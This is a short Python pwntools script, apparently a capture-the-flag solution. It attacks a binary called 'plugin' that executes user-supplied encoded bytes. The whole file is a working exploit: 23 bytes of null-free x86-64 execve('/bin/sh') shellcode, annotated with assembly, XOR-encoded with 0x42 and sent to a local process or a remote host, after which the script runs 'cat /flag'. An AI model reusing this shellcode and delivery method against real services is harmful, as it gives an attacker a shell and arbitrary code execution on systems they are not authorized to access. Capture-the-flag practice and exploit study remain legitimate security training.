from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

# 23 字节 execve("/bin/sh", NULL, NULL)，不含 0x00
SHELLCODE = (
    b"\x48\x31\xf6"                  # xor    rsi, rsi
    b"\x56"                          # push   rsi
    b"\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68"  # mov rdi, 0x68732f2f6e69622f
    b"\x57"                          # push   rdi
    b"\x54"                          # push   rsp
    b"\x5f"                          # pop    rdi
    b"\x6a\x3b"                      # push   0x3b
    b"\x58"                          # pop    rax
    b"\x99"                          # cdq
    b"\x0f\x05"                      # syscall
)

assert len(SHELLCODE) == 23


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process('./plugin')


io = start()
io.recvuntil("请粘贴插件（已编码，max 32 bytes）：".encode())
io.sendline(xor(SHELLCODE, 0x42))
io.recvuntil("正在执行...".encode())

io.sendline(b"cat /flag")
print(io.recvall(timeout=3).decode(errors='replace'), end='')
